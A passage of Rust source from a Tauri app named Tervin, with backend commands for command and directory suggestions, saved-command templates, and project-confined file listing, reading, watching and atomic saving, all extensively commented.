        }
        scored.sort_by(|a, b| {
            b.0.partial_cmp(&a.0)
                .unwrap_or(std::cmp::Ordering::Equal)
                // A stable tiebreak, so the list does not reshuffle between keystrokes.
                .then_with(|| a.1.command.cmp(&b.1.command))
        });
        scored.truncate(limit.clamp(1, 200));

        Ok(scored
            .into_iter()
            .map(|(_, hit)| CommandSuggestion {
                failed_last_time: hit.failed_last_time(),
                age_hours: hit.age_hours.min(f64::from(u32::MAX)) as u32,
                uses: hit.uses,
                command: hit.command,
            })
            .collect())
    })
    .await
}

/// One command line for what the person described, from the model endpoint they chose (#566).
///
/// What is sent is the description typed into the box and a fixed instruction asking for one
/// line, and nothing else: no directory, no history, no scrollback. Only a model endpoint is
/// asked, never an agent that could act on the words, and the line comes back to be filled at
/// the prompt by the window, which types it without a Return. Nothing here writes to a pane.
#[tauri::command]
pub async fn propose_command_line(
    state: State<'_, Arc<AppState>>,
    runtime_id: String,
    description: String,
) -> Result<String> {
    let runtime = state.agents.read().get(&runtime_id).ok_or_else(|| {
        CommandError::new("unknown_runtime", format!("no runtime called {runtime_id}"))
    })?;
    agent_runtime::local::propose_command_line(runtime.as_ref(), &description)
        .await
        .map_err(|e| CommandError::new("propose_command_line", e))
}

/// A directory offered for `cd`, with why it ranked where it did.
#[derive(Debug, Serialize)]
pub struct DirSuggestion {
    pub path: String,
    /// The last component, for a compact list.
    pub name: String,
    pub visits: u32,
    /// Rounded to whole hours; the UI turns it into "3d".
    pub age_hours: u32,
    /// True when the directory is gone. Shown rather than hidden, with the offer to
    /// forget it — silently dropping it would look like the history had lost something.
    pub missing: bool,
}

/// Directories you have actually been in, ranked for a query.
///
/// Two signals, combined rather than chosen between: how well the path matches what was
/// typed, and frecency. Matching alone puts a directory visited once above the one lived
/// in daily; frecency alone ignores the query. The fuzzy score dominates once something
/// is typed, which is what makes an empty box show "where I usually am" and a typed one
/// show "the thing I mean".
#[tauri::command]
pub async fn recent_directories(
    state: State<'_, Arc<AppState>>,
    query: String,
    limit: usize,
) -> Result<Vec<DirSuggestion>> {
    let store = state.store.clone();
    blocking(move || {
        let mut dirs = store
            .recent_directories()
            .map_err(|e| CommandError::new("recent_dirs", e))?;

        let query = query.trim().to_string();
        let mut scored: Vec<(f64, block_engine::RecentDir)> = Vec::new();
        let mut matcher = file_index::fuzzy::Matcher::default();

        for dir in dirs.drain(..) {
            let score = if query.is_empty() {
                dir.frecency()
            } else {
                // Matched against the whole path, not just the last component: people
                // type `app/src` as readily as `src`.
                match matcher.score(&query, &dir.path) {
                    Some(m) => f64::from(m.score) + dir.frecency(),
                    None => continue,
                }
            };
            scored.push((score, dir));
        }

        scored.sort_by(|a, b| {
            b.0.partial_cmp(&a.0)
                .unwrap_or(std::cmp::Ordering::Equal)
                // A stable tiebreak, so the list does not reshuffle between keystrokes.
                .then_with(|| a.1.path.cmp(&b.1.path))
        });
        scored.truncate(limit.clamp(1, 200));

        Ok(scored
            .into_iter()
            .map(|(_, dir)| DirSuggestion {
                name: std::path::Path::new(&dir.path)
                    .file_name()
                    .and_then(|s| s.to_str())
                    .unwrap_or(&dir.path)
                    .to_string(),
                // Checked at query time rather than on record: a directory is deleted
                // long after it was visited, and a stale flag is worse than none.
                missing: !std::path::Path::new(&dir.path).is_dir(),
                age_hours: dir.age_hours.min(f64::from(u32::MAX)) as u32,
                visits: dir.visits,
                path: dir.path,
            })
            .collect())
    })
    .await
}

#[tauri::command]
pub async fn saved_command_upsert(
    state: State<'_, Arc<AppState>>,
    name: String,
    template: String,
    description: Option<String>,
) -> Result<()> {
    let store = state.store.clone();
    blocking(move || {
        store
            .upsert_saved_command(&block_engine::SavedCommand {
                // Only used for a brand-new command; a save under an existing name keeps
                // the id the row already has.
                id: format!("sc_{}", uuid::Uuid::new_v4().simple()),
                name,
                template,
                description: description.filter(|d| !d.trim().is_empty()),
                uses: 0,
            })
            .map_err(CommandError::from)
    })
    .await
}

#[tauri::command]
pub async fn saved_command_delete(state: State<'_, Arc<AppState>>, id: String) -> Result<()> {
    let store = state.store.clone();
    blocking(move || store.delete_saved_command(&id).map_err(CommandError::from)).await
}

/// Fill a saved command's holes and note that it was used.
///
/// Rendered in Rust rather than in the UI for the same reason the parameters are: one
/// implementation of what a hole is.
#[tauri::command]
pub async fn saved_command_render(
    state: State<'_, Arc<AppState>>,
    id: String,
    template: String,
    values: Vec<(String, String)>,
) -> Result<String> {
    let store = state.store.clone();
    blocking(move || {
        // Recorded even if the user never sends the line: they reached for it, which is
        // what the ranking is trying to measure.
        let _ = store.record_saved_command_use(&id);
        Ok(block_engine::saved::render(&template, &values))
    })
    .await
}

/// Forget a directory, for one that no longer exists.
#[tauri::command]
pub async fn forget_directory(state: State<'_, Arc<AppState>>, path: String) -> Result<()> {
    let store = state.store.clone();
    blocking(move || store.forget_directory(&path).map_err(CommandError::from)).await
}

/// One entry in a directory listing.
#[derive(Debug, Serialize)]
pub struct DirEntry {
    pub name: String,
    pub path: String,
    pub is_dir: bool,
    /// True for a dot-file. Reported rather than filtered, so the explorer can offer
    /// to show them without a second round trip.
    pub hidden: bool,
    /// True where git's own ignore rules were observed to exclude it — `hidden`'s
    /// reasoning, one field down: reported rather than filtered, so the explorer can
    /// offer to show them without a second round trip. Hidden and ignored are separate
    /// facts: `.gitignore` itself is the first true and not the second.
    ///
    /// Only git's rules, and only when a repository contains the entry. A `.ignore`
    /// file is ripgrep's convention and marks nothing here. When an entry's type could
    /// not be read, only the directory *bit* degrades to false — a directory-only rule
    /// like `target/` then under-claims, but a name rule like `secret.env` still
    /// matches and still marks it. The refusal to guess is per-question, not
    /// per-field.
    pub ignored: bool,
    /// True when this is a symlink, because following one silently is how a file tree
    /// ends up walking in circles.
    pub symlink: bool,
}

/// List one directory, for the file explorer.
///
/// Deliberately one level at a time. A tree that eagerly reads a whole repository
/// spends seconds on `node_modules` before drawing anything, and the file index — which
/// does walk broadly — is for search, not for browsing.
///
/// The listing is bounded: a directory with a hundred thousand entries in it would
/// otherwise stall the UI thread rendering rows nobody will scroll to.
///
/// It is also confined to the open project, and to the worktrees Tervin cut for
/// running Threads. The explorer only ever asks for a path a previous listing handed
/// it, so the confinement costs it nothing — except for a symlinked directory that
/// leaves the project, which the tree used to follow and now refuses with the
/// destination named.
#[tauri::command]
pub async fn fs_list_dir(
    state: State<'_, Arc<AppState>>,
    path: Option<String>,
) -> Result<Vec<DirEntry>> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    blocking(move || list_project_directory(path, &root, &worktrees)).await
}

/// All of [`fs_list_dir`] but the state lookup, so a test drives what the command runs
/// rather than a second copy of it.
pub fn list_project_directory(
    requested: Option<String>,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<Vec<DirEntry>> {
    const MAX_ENTRIES: usize = 2_000;

    let target = confined_to_project(requested, project_root, thread_worktrees)?;

    let read = std::fs::read_dir(&target)
        .map_err(|e| CommandError::new("read_dir", format!("{}: {e}", target.display())))?;

    // Asked per child of git's own rules, by the matcher the file index carries, so
    // the flag is a claim about something observed rather than about a name missing
    // from a second listing. Outside a repository nothing is claimed and every entry
    // reads unignored.
    let mut ignores = file_index::GitIgnores::for_directory(&target);

    let mut entries: Vec<DirEntry> = Vec::new();
    for item in read.flatten() {
        if entries.len() >= MAX_ENTRIES {
            break;
        }
        let file_name = item.file_name();
        let name = file_name.to_string_lossy().to_string();
        // `file_type` does not follow symlinks, which is what is wanted: a link to
        // a directory should be marked, not silently descended into.
        let file_type = item.file_type().ok();
        let symlink = file_type.is_some_and(|t| t.is_symlink());
        let is_dir = if symlink {
            // Resolve only to decide whether it is expandable.
            item.path().is_dir()
        } else {
            file_type.is_some_and(|t| t.is_dir())
        };
        entries.push(DirEntry {
            hidden: name.starts_with('.'),
            // The unresolved type, not `is_dir`: git reads a symlink as a file
            // whatever it points at, so a rule written `target/` does not hide a link
            // named `target`. A type that could not be read arrives as false, which
            // asks the question in the direction that under-claims.
            ignored: ignores.ignores(&file_name, file_type.is_some_and(|t| t.is_dir())),
            path: item.path().display().to_string(),
            name,
            is_dir,
            symlink,
        });
    }

    // Directories first, then case-insensitive by name — the order every file tree
    // uses, and the one people can scan without reading.
    entries.sort_by(|a, b| {
        b.is_dir
            .cmp(&a.is_dir)
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    Ok(entries)
}

/// One text file, read whole.
#[derive(Debug, Serialize)]
pub struct TextFile {
    /// Where the read actually went, after symlinks. The requested path is the
    /// caller's; this is the one the bytes came out of, and they differ whenever a
    /// link is involved.
    pub path: String,
    pub bytes: u64,
    pub text: String,
    /// Why this file cannot be written, or `None` when a write handle opened on it.
    ///
    /// The honesty rule's shape rather than a permission bit: the answer comes from
    /// [`observe_writability`], which opens the file for writing and closes it again,
    /// so what `None` means is *a write was observed to be possible a moment ago* and
    /// not *the mode bits look right*. `metadata().permissions().readonly()` reads the
    /// three write bits and would have called a file on a read-only mount, a file
    /// another user owns, and a file an ACL or the macOS `uchg` flag protects all
    /// writable — and the panel would then have drawn an editor over each of them and
    /// found out at Save.
    ///
    /// `Some` carries the operating system's own sentence, because the panel prints it
    /// verbatim; a Tervin-authored "not writable" would lose the difference between a
    /// permission, a read-only filesystem and a locked file.
    ///
    /// Nothing here is a promise about the save that follows. A file can become
    /// unwritable between this read and that write, which is why [`fs_write_text`]
    /// checks nothing on the strength of this field and simply reports what the write
    /// did. What it buys is the offer: an editor is drawn only where writing was
    /// observed to work, rather than after somebody has typed into one.
    pub not_writable: Option<String>,
}

/// The largest file [`fs_read_text`] will read and [`fs_write_text`] will write.
///
/// **A mebibyte was a viewer's number and this is an editor.** It was chosen when the
/// panel rendered markdown — the largest document in this repository was then about
/// 120 KB — and it survived into a coding environment where the largest file in the
/// tree is `crates/tervin-app/src/commands.rs` at about 651 KB. That is within a
/// factor of 1.6 of the old cap: one crate's ordinary growth
/// would have taken the file this panel is most likely to be pointed at out of reach,
/// and the failure would have arrived as a refusal to open a source file somebody was
/// looking at in the explorer.
///
/// **What four mebibytes admits.** Every source file in this repository six times over,
/// and the generated files that sit beside source and are legitimately opened: a
/// `package-lock.json`, a `Cargo.lock`, a schema dump, a CSV fixture. Those are the
/// files that cross a megabyte in normal work.
///
/// **What it still refuses, by size alone and before a byte is read into memory.** A
/// core dump, a database, a heap snapshot, a recording, a compiled binary, a model
/// checkpoint. Every one of those is orders of magnitude above this rather than just
/// over it, which is what makes the line a line rather than a coin toss — nobody's
/// source file is 4 MiB and nobody's core dump is 3.
///
/// **Why not higher.** The file exists three times per open — on disk, in the string
/// this command returns across IPC, and in the buffer the editor types into — and a save
/// re-reads the whole file to compare it byte for byte before writing. Those costs are
/// linear and known. What is *not* measured, and is written down rather than implied, is
/// how a file near this cap behaves in the panel's editor, which parses it with a real
/// grammar and re-parses on every keystroke. CodeMirror parses incrementally and only as
/// far as the viewport, so the cost is not the file's length on each key — but nobody has
/// timed a 4 MiB file in this panel, so this number is the point past which Tervin
/// refuses and it is not a promise about how every file under it feels to edit.
///
/// **The principle does not move with the number.** Over the cap is a refusal naming
/// both figures and what can still be done, never a truncation — truncating in an editor
/// means saving part of a file over the whole of it, which is the one outcome this panel
/// may not have. A file that is not UTF-8 is refused by name for the same reason: a
/// lossy decode round-trips wrongly, and a wrong round trip through Save is data loss
/// with a green tick on it.
const MAX_TEXT_FILE: u64 = 4 * 1024 * 1024;

/// Read one text file out of the open project, for the markdown viewer.
///
/// Confined by exactly the helper [`fs_list_dir`] uses, and deliberately not by a
/// second rule of its own: the explorer hands this a path a listing produced, so the
/// two commands are asked about the same tree and a containment they disagreed about
/// would be a containment nobody could reason about.
///
/// It is a viewer's read and nothing more. There is no write route here, no execution
/// route, and the bytes go to the UI as a string — a file that is not UTF-8 is refused
/// rather than lossily converted, because a viewer that renders `<?>` where a byte was
/// is claiming to have read something it did not.
#[tauri::command]
pub async fn fs_read_text(state: State<'_, Arc<AppState>>, path: String) -> Result<TextFile> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    blocking(move || read_project_text(path, &root, &worktrees)).await
}

/// All of [`fs_read_text`] but the state lookup, so a test drives what the command
/// runs rather than a second copy of it.
pub fn read_project_text(
    requested: String,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<TextFile> {
    let target = confined_to_project(Some(requested), project_root, thread_worktrees)?;

    let meta = std::fs::metadata(&target)
        .map_err(|e| CommandError::new("no_such_path", format!("{}: {e}", target.display())))?;
    if !meta.is_file() {
        return Err(CommandError::new(
            "not_a_file",
            format!("{} is not a file.", target.display()),
        ));
    }
    if meta.len() > MAX_TEXT_FILE {
        // What is still possible, not just what is refused. A refusal that names no way
        // forward reads as a missing feature, and this one is a bound rather than an
        // absence: the file is right there and a pane can open it.
        return Err(CommandError::new(
            "file_too_large",
            format!(
                "{} is {} bytes; this panel opens at most {} and will not show part of a file as though it were the whole. A pane can still open it: `less {}`, or your own editor.",
                target.display(),
                meta.len(),
                MAX_TEXT_FILE,
                target.display()
            ),
        ));
    }

    let bytes = std::fs::read(&target)
        .map_err(|e| CommandError::new("read_failed", format!("{}: {e}", target.display())))?;
    let bytes_read = bytes.len() as u64;
    let text = String::from_utf8(bytes).map_err(|e| {
        CommandError::new(
            "not_text",
            format!(
                "{} is not UTF-8 text; the first byte that is not runs at offset {}. A pane can read it as bytes: `od -c {}`.",
                target.display(),
                e.utf8_error().valid_up_to(),
                target.display()
            ),
        )
    })?;

    Ok(TextFile {
        // The length of what was read, not the length `metadata` reported: a file
        // being appended to between the two would make the second a claim about
        // bytes this answer does not contain.
        bytes: bytes_read,
        not_writable: observe_writability(&target),
        path: target.display().to_string(),
        text,
    })
}

/// Whether this process can write to a file, found out by trying it.
///
/// `None` is "a write handle opened", which is an observation. `Some` is the operating
/// system's own sentence about why one did not.
///
/// The handle is opened without `truncate` and without `append` and dropped
/// immediately, so nothing about the file changes — not its length, not its contents,
/// and on the platforms that distinguish them not its modification time either. What is
/// being asked is the question `open(2)` answers and `stat(2)` cannot: the mode bits are
/// one of several things that can refuse a write, and the others — a read-only mount, an
/// ACL, macOS's `uchg` flag, another user's file with a friendly-looking 644 — are
/// invisible to a permissions check and are exactly the cases where an editor drawn on
/// the strength of one wastes somebody's typing.
///
/// It costs one `open` and one `close` per read, which is the reason it is done here
/// rather than at Save: knowing before the editor is drawn is the whole point.
fn observe_writability(target: &Path) -> Option<String> {
    match std::fs::OpenOptions::new().write(true).open(target) {
        Ok(_) => None,
        Err(e) => Some(format!("{} cannot be written: {e}", target.display())),
    }
}

/// What a save did, in the terms the panel reports it in.
#[derive(Debug, Serialize)]
pub struct WrittenFile {
    /// The file the bytes went into, after symlinks — the same resolution the read
    /// reported, so the notice names the file that changed rather than the link
    /// somebody clicked.
    pub path: String,
    pub bytes: u64,
}

/// Write one text file back into the open project, for the file panel's editor.
///
/// Confined by [`confined_to_project`] and by nothing else, which is deliberate and is
/// the same argument [`fs_read_text`] makes: the explorer lists a tree, the panel reads
/// a file out of it, and this writes one back into it. Three boundaries for one tree
/// would eventually be three different trees, and the one that decides where a *write*
/// lands is the one where a disagreement costs a file.
///
/// It replaces a file that already exists and creates nothing. That falls out of
/// `confined_to_project` canonicalising — a path naming nothing cannot be resolved, so
/// it is refused before "should this be created" is a question — and it is left that way
/// on purpose: the panel is opened from a row in the explorer, so every file it can be
/// looking at is one that is already there.
///
/// **`expected` is the whole file as it was read**, and the write is refused when the
/// bytes on disk are not those. Comparing lengths would have been cheaper and would
/// have waved through the case that costs most: an editor's save, a `sed -i`, or an
/// agent's edit that happens to leave the file the same size. The panel already holds
/// the text it read, so the exact comparison costs one string across IPC and one read
/// here, against a file this module caps at a mebibyte.
///
/// Not gated through Tervin Rules, for the reason [`plan_save`] gives: what the rules
/// engine exists to gate is an action an *agent* takes on a user's files. This is a
/// person editing a file in front of them and pressing Save.
#[tauri::command]
pub async fn fs_write_text(
    state: State<'_, Arc<AppState>>,
    path: String,
    expected: String,
    text: String,
) -> Result<WrittenFile> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    let files = state.inner().clone();
    blocking(move || {
        save_project_text(&files.open_files, path, &expected, &text, &root, &worktrees)
    })
    .await
}

/// All of [`fs_write_text`] but the state lookup: the write, and the watch baseline that
/// has to move with it.
///
/// The pairing is the whole reason this exists beside [`write_project_text`] rather than
/// inside the command. Tervin's own save changes the file the watcher is watching, so
/// without the second half the next thing the panel is told is that the file changed on
/// disk — about a change the person reading the notice made in that panel a moment
/// earlier. A warning that fires on your own save is a warning people learn to ignore,
/// which costs the ones that matter. Nothing happens in the second half if the file is
/// not being watched.
pub fn save_project_text(
    files: &crate::open_files::OpenFiles,
    requested: String,
    expected: &str,
    text: &str,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<WrittenFile> {
    let written = write_project_text(requested, expected, text, project_root, thread_worktrees)?;
    files.note_written(Path::new(&written.path), text);
    Ok(written)
}

/// Watch one open file, so a change to it is noticed while it is open rather than at Save.
///
/// **The narrowness is the decision.** `crate::open_files` opens with the argument in
/// full: the explorer refuses to watch the *tree* and that refusal stands, because a
/// watcher on a repository is a permanent cost for something you look at occasionally
/// and because rows that move while you read them are worse than rows a few seconds old.
/// This watches the file that is on screen with an editor over it, and the only thing it
/// can make move is a line about that file.
///
/// Registration is explicit on both ends — this on open, [`fs_watch_close`] on close —
/// so the set is exactly what the panel is showing and cannot grow behind anybody's
/// back. It is bounded as well, and the bound is a refusal with a sentence rather than a
/// silent eviction: a watch that has been dropped without saying so is the one thing
/// worse than no watch at all.
///
/// `expected` is the file exactly as the panel read it — the same string it will hand
/// [`fs_write_text`]. The baseline is the caller's copy and never a fresh read here,
/// because a read taken now would hash whatever is on disk at this instant, so a change
/// made between the panel's read and this call would quietly become the baseline and
/// would never be reported.
///
/// **When it cannot watch, it says so.** A file that could not be stat-ed or read comes
/// back with `watching: false` and the reason, and nothing is registered. The check at
/// Save is unchanged and still refuses a write over somebody else's edit, so what a false
/// costs is the early warning and nothing else. No path here reports a watch it does not
/// have.
#[tauri::command]
pub async fn fs_watch_open(
    state: State<'_, Arc<AppState>>,
    path: String,
    expected: String,
) -> Result<crate::open_files::WatchedFile> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    let files = state.inner().clone();
    blocking(move || watch_project_file(&files.open_files, path, &expected, &root, &worktrees))
        .await
}

/// All of [`fs_watch_open`] but the state lookup, so a test drives what the command runs
/// rather than a second copy of it.
pub fn watch_project_file(
    files: &crate::open_files::OpenFiles,
    requested: String,
    expected: &str,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<crate::open_files::WatchedFile> {
    let target = confined_to_project(Some(requested), project_root, thread_worktrees)?;
    Ok(files.watch(target, expected))
}

/// Stop watching a file the panel has closed.
///
/// Answers whether anything was watching it, which is the honest half: closing a path
/// nothing was watching is not an error — a file whose watch was refused is closed the
/// same way as one whose watch was established — and a caller that believed otherwise
/// should be able to find out rather than be told nothing.
#[tauri::command]
pub async fn fs_watch_close(state: State<'_, Arc<AppState>>, path: String) -> Result<bool> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    let files = state.inner().clone();
    blocking(move || forget_project_file(&files.open_files, path, &root, &worktrees)).await
}

/// All of [`fs_watch_close`] but the state lookup, so a test drives what the command runs
/// rather than a second copy of it.
pub fn forget_project_file(
    files: &crate::open_files::OpenFiles,
    requested: String,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<bool> {
    let target = confined_to_project(Some(requested), project_root, thread_worktrees)?;
    Ok(files.forget(&target))
}

/// All of [`fs_write_text`] but the state lookup, so a test drives what the command
/// runs rather than a second copy of it.
pub fn write_project_text(
    requested: String,
    expected: &str,
    text: &str,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<WrittenFile> {
    let target = confined_to_project(Some(requested), project_root, thread_worktrees)?;

    // Canonicalised already, so this is the file the link pointed at and not the link.
    let meta = std::fs::metadata(&target)
        .map_err(|e| CommandError::new("no_such_path", format!("{}: {e}", target.display())))?;
    if !meta.is_file() {
        return Err(CommandError::new(
            "not_a_file",
            format!("{} is not a file.", target.display()),
        ));
    }

    // The reader's cap, applied to the writer, because the pair has to agree: a file
    // written here that this panel could not open again would be a file the panel put
    // out of its own reach.
    if text.len() as u64 > MAX_TEXT_FILE {
        return Err(CommandError::new(
            "file_too_large",
            format!(
                "This edit is {} bytes; {} writes at most {}. Nothing was written and the edit is still here: shorten it, or copy it out of the panel.",
                text.len(),
                target.display(),
                MAX_TEXT_FILE
            ),
        ));
    }

    let on_disk = std::fs::read(&target)
        .map_err(|e| CommandError::new("read_failed", format!("{}: {e}", target.display())))?;
    if on_disk != expected.as_bytes() {
        // Both counts when they differ, because that is the sentence somebody can act
        // on — and neither when they do not, because "1024 bytes now, 1024 then" reads
        // as a contradiction of the claim it is attached to. The lengths matching is
        // precisely the case a cheaper check would have missed.
        let how = if on_disk.len() == expected.len() {
            "the same number of bytes, holding something else".to_string()
        } else {
            format!(
                "{} bytes now, {} when it was opened",
                on_disk.len(),
                expected.len()
            )
        };
        return Err(CommandError::new(
            "changed_on_disk",
            format!(
                "{} has changed on disk since it was opened here: {}. Nothing was written.",
                target.display(),
                how
            ),
        ));
    }

    // A half-written source file is worse than an unchanged one: the compiler, the
    // shell and the agent reading it next all see whatever the interrupted write left.
    //
    // The mode goes with the contents. A rename replaces the file with the temporary
    // one, and a temporary one is created at whatever the umask allows — so without
    // this, saving a `755` hook or an `executable.sh` from the panel would silently
    // drop its execute bit and the next run of it would fail as "permission denied"
    // with nothing on screen having said an edit changed that.
    replace_beside(
        &target,
        text,
        Some(meta.permissions()),
        Some(expected.as_bytes()),
        &|dir, _| inside_project(dir, project_root, thread_worktrees),
    )?;

    Ok(WrittenFile {
        path: target.display().to_string(),
        bytes: text.len() as u64,
    })
}

/// Replace `target` with `text` atomically, by way of a temporary file beside it that
/// nothing else could have put there, in the directory the caller checked and no other.
///
/// Beside it, so the rename cannot cross a filesystem and quietly become a copy. The
/// temporary name is [`crate::work::temp_path`]'s and the open is exclusive, for the
/// reason that function gives: a name derived from the target's was one a repository
/// could commit a symlink at, and writing through it put the user's save into whatever
/// file the link chose. `permissions` are set on the open handle, so they reach the file
/// this call created and nothing a path could be swapped for.
///
/// Four saves of project text come here: a project file, a plan, a notebook and a Spec.
/// The destination need not exist, since a Spec save restores a deleted file: nothing
/// here opens or reads it, and the rename makes it.
///
/// **The directory is held, and asked where it is.** An exclusive create protects the
/// last name in a path and none of the ones before it: between the caller's check and
/// this write, `src` can be renamed away and a link to somewhere else left in its place,
/// and both the create and the rename would follow it. So the parent is opened once,
/// the kernel is asked for that open directory's real path, `inside` decides on that
/// answer, and the create and the rename are then relative to the descriptor. A swap
/// before the open is seen by `inside`; a swap after it moves a name and not the
/// directory this holds.
///
/// **What that holds against, and what it does not.** It holds against what a
/// repository can contain: a link, `..`, a link swapped in for a directory. It does not
/// stop a process running as the same user from renaming the held directory itself to
/// somewhere else while the save is in flight, because a descriptor keeps a directory
/// and not the place it is in, and no second look at a path closes that: it moves the
/// gap. So the kernel is asked again, once, after the rename. That is a sample and not a
/// watch: a directory moved out and back between the two samples is not detected, and
/// the save reports success. A directory found outside on the second sample is answered
/// with a refusal, and with the file that had the name before the save put back over what
/// the save wrote: it was given a second name in the held directory just before the rename,
/// a hard link, and is renamed back (#246). Where there was no file, or the link could not
/// be made, the destination name is unlinked instead, by name, so a competing process that
/// renamed the new file first leaves it where it put it; any error from either is in the
/// refusal, which says which happened. That is detection after the fact, of a process that
/// could already write to both places.
///
/// **`expected` makes it a compare-and-replace, for a caller that read the file first**
/// (#246). What has the name is read again through the held directory just before the
/// rename, and a save over a file that is no longer what the caller was shown is refused
/// with `changed_on_disk` and writes nothing. The window from that read to the rename is
/// left: a rename does not depend on what it replaces. `None` keeps a save that has no
/// such expectation as it was.
///
/// `inside` is handed both the kernel's name for the held directory and that directory's
/// own `fstat`, taken on the descriptor the writes go through. A caller that decides by
/// location reads the name; one that decides by identity reads the `fstat`, because the
/// name is reusable and can reach another directory by the time it is read
/// (pane-and-file-writes review round 3, finding 2).
///
/// macOS and Linux only. Anywhere else there is no way to ask where an open directory
/// is, and the save is refused rather than made by path.
pub(crate) fn replace_beside(
    target: &Path,
    text: &str,
    permissions: Option<std::fs::Permissions>,
    expected: Option<&[u8]>,
    inside: &dyn Fn(&Path, &std::fs::Metadata) -> bool,
) -> Result<()> {
    replace_beside_after(target, text, permissions, expected, inside, |_| {})
}

/// What a save expects to find under the name it writes.
#[derive(Clone, Copy)]
pub(crate) enum Expected<'a> {
    /// Nothing is compared: [`replace_beside`] with `None`.
    Anything,
    /// No file: a save that read nothing only creates, and is refused as `already_exists`
    /// rather than replacing a file it never saw (#673).
    Absent,
    /// The bytes the caller read: [`replace_beside`] with `Some`.
    Text(&'a [u8]),
}

/// [`replace_beside`], with [`Expected::Absent`] as well.
pub(crate) fn write_beside(
    target: &Path,
    text: &str,
    expected: Expected<'_>,
    inside: &dyn Fn(&Path, &std::fs::Metadata) -> bool,
) -> Result<()> {
    write_beside_after(target, text, None, expected, inside, |_| {})
}

fn replace_beside_after(
    target: &Path,
    text: &str,
    permissions: Option<std::fs::Permissions>,
    expected: Option<&[u8]>,
    inside: &dyn Fn(&Path, &std::fs::Metadata) -> bool,
    interference: impl FnOnce(&Path),
) -> Result<()> {
    let expected = expected.map_or(Expected::Anything, Expected::Text);
    write_beside_after(target, text, permissions, expected, inside, interference)
}

/// [`replace_beside`], with `interference` run where another process could act: after
/// every check the caller made and before the directory is opened. A race cannot be
/// scheduled, so the tests stand in this gap instead.
///
/// It is handed the temporary file's path, the name this save is about to create, so a
/// test can put a link at that exact name first. That is the only way to show the create
/// is exclusive: a link planted at any other name proves only that the name was avoided.
#[cfg(any(target_os = "macos", target_os = "linux"))]
fn write_beside_after(
    target: &Path,
    text: &str,
    permissions: Option<std::fs::Permissions>,
    expected: Expected<'_>,
    inside: &dyn Fn(&Path, &std::fs::Metadata) -> bool,
    interference: impl FnOnce(&Path),
) -> Result<()> {
    use std::io::{Read, Write};
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    use std::os::unix::ffi::OsStrExt;

    let failed = |e: std::io::Error, at: &Path| {
        CommandError::new("write_failed", format!("{}: {e}", at.display()))
    };
    let c_string = |name: &std::ffi::OsStr| {
        std::ffi::CString::new(name.as_bytes()).map_err(|e| failed(e.into(), target))
    };
    let parent = target.parent().unwrap_or(Path::new("."));
    let name = target.file_name().unwrap_or_default();
    let temp_name = crate::work::temp_path(Path::new(""), &name.to_string_lossy());
    let temp = parent.join(&temp_name);
    let (parent_c, name_c, temp_c) = (
        c_string(parent.as_os_str())?,
        c_string(name)?,
        c_string(temp_name.as_os_str())?,
    );

    interference(&temp);

    let moved = |detail: String| {
        CommandError::new(
            "write_failed",
            format!(
                "{} is no longer the directory Tervin checked: {detail}. Nothing was written.",
                parent.display()
            ),
        )
    };
    let dir = open_directory(None, &parent_c).map_err(|e| moved(e.to_string()))?;
    // Once: a descriptor's device and inode do not change while it is held.
    let held = dir
        .try_clone()
        .and_then(|dir| std::fs::File::from(dir).metadata())
        .map_err(|e| moved(e.to_string()))?;
    let real = held_directory_path(&dir).map_err(|e| moved(e.to_string()))?;
    if !inside(&real, &held) {
        return Err(moved(format!("it is now {}", real.display())));
    }

    // The mode `create_new` asks for, so the umask decides as it did before.
    const MODE: libc::c_uint = 0o666;
    // SAFETY: `dir` is open and `temp_c` is a NUL-terminated string that outlives the
    // call; `O_CREAT` reads the mode argument and one is passed.
    let fd = retrying(|| unsafe {
        libc::openat(
            dir.as_raw_fd(),
            temp_c.as_ptr(),
            libc::O_WRONLY | libc::O_CREAT | libc::O_EXCL | libc::O_NOFOLLOW | libc::O_CLOEXEC,
            MODE,
        )
    })
    .map_err(|e| failed(e, &temp))?;
    // SAFETY: `fd` was returned by the `openat` above and nothing else owns it.
    let mut file = std::fs::File::from(unsafe { OwnedFd::from_raw_fd(fd) });
    let written = permissions
        .map_or(Ok(()), |p| file.set_permissions(p))
        .and_then(|()| file.write_all(text.as_bytes()))
        // Before the rename, so a crash between the two cannot leave the name pointing
        // at a file that is present and empty.
        .and_then(|()| file.sync_all());
    drop(file);

    // Asked before the rename, because afterwards there is no telling: whether a file
    // had this name is half of the sentence owed if the directory turns out to have
    // left. Only "no such file" counts as nothing there; an answer that could not be
    // had is not one.
    let mut unread = std::mem::MaybeUninit::<libc::stat>::uninit();
    // SAFETY: `dir` is open, `name_c` is a NUL-terminated string that outlives the call,
    // and `unread` is room for the one `stat` the call may write, which is never read.
    let replaces = retrying(|| unsafe {
        libc::fstatat(
            dir.as_raw_fd(),
            name_c.as_ptr(),
            unread.as_mut_ptr(),
            libc::AT_SYMLINK_NOFOLLOW,
        )
    })
    .map_or_else(|e| e.kind() != std::io::ErrorKind::NotFound, |_| true);

    // **Compare, then replace (#246).** A caller that read the file hands over what it read,
    // and what has the name now is read again through the held directory, as late as this:
    // another program's save landing after the caller's check is refused rather than
    // replaced. The window left is from this read to the `renameat` below, which no
    // rename can close; a rename is not conditional on what it replaces.
    let changed = match (&written, expected) {
        (Ok(()), Expected::Text(expected)) => {
            // SAFETY: `dir` is open and `name_c` is a NUL-terminated string that outlives
            // the call.
            let now = retrying(|| unsafe {
                libc::openat(
                    dir.as_raw_fd(),
                    name_c.as_ptr(),
                    libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC,
                )
            })
            .and_then(|fd| {
                // SAFETY: `fd` was returned by the `openat` above and nothing else owns it.
                let file = std::fs::File::from(unsafe { OwnedFd::from_raw_fd(fd) });
                if !file.metadata()?.is_file() {
